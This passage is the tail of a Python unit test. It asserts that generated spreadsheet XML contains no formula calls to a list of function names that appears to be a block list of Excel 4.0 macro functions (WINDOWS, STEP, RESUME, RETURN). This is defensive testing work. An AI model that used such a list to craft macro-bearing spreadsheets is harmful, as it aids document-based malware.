                "WINDOWS", "STEP", "RESUME", "RETURN",
            ):
                self.assertNotIn(f"<f>{fn}(", sheet_xml)


if __name__ == "__main__":
    unittest.main()
